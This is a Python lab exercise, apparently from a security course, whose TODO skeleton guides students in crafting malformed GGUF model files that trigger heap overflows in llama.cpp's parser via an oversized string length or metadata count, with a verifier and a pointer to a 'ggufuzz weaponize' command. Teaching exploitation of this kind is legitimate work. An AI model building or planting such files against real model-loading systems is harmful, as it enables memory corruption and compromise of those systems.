#!/usr/bin/env python3
"""Lab 3: CVE weaponization exercise.

Craft a weaponized GGUF file that triggers CVE-2026-33298 (heap overflow
via string length mismatch).
"""
import struct
import sys
import os

OUTPUT = "my_weaponized.gguf"


def craft_cve_2026_33298():
    """Build a GGUF file that triggers heap overflow via oversized string length.

    The vulnerable code path in llama.cpp:
        size_t len = gguf_read_u64(file);   // Reads our crafted length
        char *str = malloc(len);             // Allocates based on our length
        fread(str, 1, len, file);            // Reads past EOF → heap overflow
    """
    buf = bytearray()

    # ── Valid header ──────────────────────────────────────────
    # TODO: Write magic b"GGUF"

    # TODO: Write version = 3 (uint32)

    # TODO: Write tensor_count = 0 (uint64) — no tensors needed

    # TODO: Write metadata_kv_count = 1 (uint64) — one poisoned entry

    # ── Poisoned metadata entry ───────────────────────────────
    # Key: a normal string
    key = b"general.architecture"
    # TODO: Write key length as uint64
    # TODO: Write key bytes

    # Value type: string (8)
    # TODO: Write value type = 8 as uint32

    # THE TRIGGER: oversized string length
    # A normal value would be len("llama") = 5
    # We write 0x7FFFFFFF (2,147,483,647)
    poison_length = 0x7FFFFFFF

    # TODO: Write poison_length as uint64

    # Write only 5 bytes of actual data — the file ends way before
    # the parser expects to stop reading
    # TODO: Write b"llama" (the parser will read far past this)

    return bytes(buf)


def craft_cve_2026_27940():
    """Build a GGUF file that triggers heap overflow via metadata count.

    The vulnerable code path:
        uint64_t n_kv = gguf_read_u64(file);
        for (uint64_t i = 0; i < n_kv; i++) {
            // reads metadata entries in a loop
            // but n_kv is attacker-controlled
        }
    """
    buf = bytearray()

    # TODO: Write valid GGUF header
    # TODO: Set metadata_kv_count to a very large number (e.g., 0xFFFFFFFF)
    # TODO: Write only 1 actual metadata entry
    # The parser will try to read 4 billion entries and go OOB

    return bytes(buf)


def verify_payload(filename):
    """Basic verification that the payload has the right structure."""
    with open(filename, "rb") as f:
        data = f.read()

    if len(data) < 24:
        print(f"FAIL: File too small ({len(data)} bytes)")
        return False

    magic = data[:4]
    if magic != b"GGUF":
        print(f"FAIL: Bad magic {magic}")
        return False

    version = struct.unpack_from("<I", data, 4)[0]
    print(f"  Magic: GGUF")
    print(f"  Version: {version}")

    tensor_count = struct.unpack_from("<Q", data, 8)[0]
    metadata_count = struct.unpack_from("<Q", data, 16)[0]
    print(f"  Tensor count: {tensor_count}")
    print(f"  Metadata count: {metadata_count}")
    print(f"  File size: {len(data)} bytes")

    # Check for the poison
    # The string length should be suspiciously large compared to file size
    # Scan for 0x7FFFFFFF in the file
    target = struct.pack("<Q", 0x7FFFFFFF)
    if target in data:
        offset = data.index(target)
        print(f"  Poison found at offset 0x{offset:04x} (string_length = 0x7FFFFFFF)")
        print(f"  File only has {len(data) - offset - 8} bytes after the length field")
        print(f"  Parser will read {0x7FFFFFFF - (len(data) - offset - 8)} bytes past EOF")
        return True

    print("  WARNING: No oversized string length found — check your implementation")
    return False


def main():
    print("=== CVE-2026-33298: Heap Overflow via String Length ===")
    print()

    payload = craft_cve_2026_33298()
    if not payload:
        print("ERROR: craft_cve_2026_33298() returned empty — fill in the TODOs!")
        sys.exit(1)

    with open(OUTPUT, "wb") as f:
        f.write(payload)

    print(f"Wrote {OUTPUT} ({len(payload)} bytes)")
    print()
    print("Verification:")
    verify_payload(OUTPUT)

    print()
    print("Compare with GGUFuzz's official weaponizer:")
    print(f"  ggufuzz weaponize --cve CVE-2026-33298 --output official.gguf")
    print(f"  xxd {OUTPUT} | head -20")
    print(f"  xxd official.gguf | head -20")


if __name__ == "__main__":
    main()
